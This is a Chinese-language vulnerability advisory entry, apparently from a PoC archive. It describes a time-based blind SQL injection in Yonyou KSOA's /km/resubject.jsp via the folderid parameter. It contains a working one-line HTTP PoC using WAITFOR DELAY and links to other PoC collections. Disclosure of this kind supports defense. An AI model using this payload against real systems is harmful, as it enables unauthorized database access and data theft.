---
title: 用友时空KSOA /km/resubject.jsp SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: 用友时空KSOA
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/tKU1EeViXPn8JeQMMLoApbPADEoZYPxQ4YATStbhxMo44tFQCW_IOqmjbSHbKBz6o7cay4OKBBtkMZzSZObgSFbVd6jUay0zu2s2W5tS
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/fengzun/articles/18335753
- https://blog.csdn.net/m0_50488257/article/details/138213493
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E6%8E%A5%E5%8F%A3com.sksoft.bill.QueryService%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4909.html
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://cn-sec.com/archives/2713840.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3PrintZP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 用友时空KSOA /km/resubject.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tKU1EeViXPn8JeQMMLoApbPADEoZYPxQ4YATStbhxMo44tFQCW_IOqmjbSHbKBz6o7cay4OKBBtkMZzSZObgSFbVd6jUay0zu2s2W5tS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：用友时空KSOA
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

用友时空KSOA（Key Soft of Architecture）是用友网络科技股份有限公司推出的大型企业集团管理软件，基于SOA架构设计，涵盖财务管理、供应链管理、人力资源管理、客户关系管理、项目管理等核心业务模块，广泛应用于大型集团企业、跨国公司、政府机关等组织。该系统采用Java EE技术架构，支持多组织、多账簿、多币种、多语言的复杂业务场景。用友时空KSOA的 /km/resubject.jsp 接口存在SQL注入漏洞，攻击者可通过 folderid 参数构造恶意SQL语句，利用 WAITFOR DELAY 函数进行时间盲注攻击，获取数据库敏感信息。

## PoC

```http
GET /km/resubject.jsp?folderid=';WAITFOR+DELAY+'0:0:5'-- HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友时空ksoa-km-resubject-jsp-sql-注入漏洞.http`](../../pocs/2026/2026_用友时空ksoa-km-resubject-jsp-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/fengzun/articles/18335753
- https://blog.csdn.net/m0_50488257/article/details/138213493
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E6%8E%A5%E5%8F%A3com.sksoft.bill.QueryService%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4909.html
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://cn-sec.com/archives/2713840.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3PrintZP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
